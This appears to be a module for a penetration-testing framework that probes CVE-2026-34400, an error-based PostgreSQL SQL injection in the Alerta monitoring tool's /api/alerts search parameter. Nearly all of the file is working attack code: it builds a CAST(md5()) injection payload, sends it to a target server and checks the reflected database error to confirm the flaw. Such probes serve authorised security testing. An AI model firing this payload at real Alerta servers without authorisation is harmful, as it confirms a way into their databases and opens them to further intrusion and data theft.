#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-34400 — Alerta /api/alerts q= PostgreSQL error-based SQLi."""

from __future__ import annotations

import hashlib
import secrets

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Alerta CVE-2026-34400 SQL injection probe",
        "description": (
            "Triggers CAST(md5()) error in Alerta search parser via q= parameter."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-34400"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-34400"],
        "tags": ["alerta", "sqli", "cve-2026-34400", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["vuln_proof"],
            "chain": {
                "suggested_followups": ["scanner/http/alerta_cve_2026_34400_detect"],
            },
        },
    }

    def run(self):
        marker = str(secrets.randbelow(900_000_000) + 100_000_000)
        digest = hashlib.md5(marker.encode()).hexdigest()
        q = (
            f'resource:"x" OR CAST(md5(\'{marker}\') AS int)=1--'
        )
        from urllib.parse import quote

        path = f"/api/alerts?q={quote(q, safe='')}"
        r = self.http_request("GET", path, allow_redirects=False)
        if not r or int(r.status_code or 0) != 500:
            print_error("Expected SQL error response")
            return False
        body = r.text or ""
        needed = (
            "invalid input syntax for type integer",
            digest,
            '"status": "error"',
            "requestId",
        )
        if not all(n in body for n in needed):
            print_error("PostgreSQL md5 cast error not reflected")
            return False
        print_success("Alerta q= SQL injection confirmed")
        self.set_info(severity="critical", cve="CVE-2026-34400", marker=marker)
        return True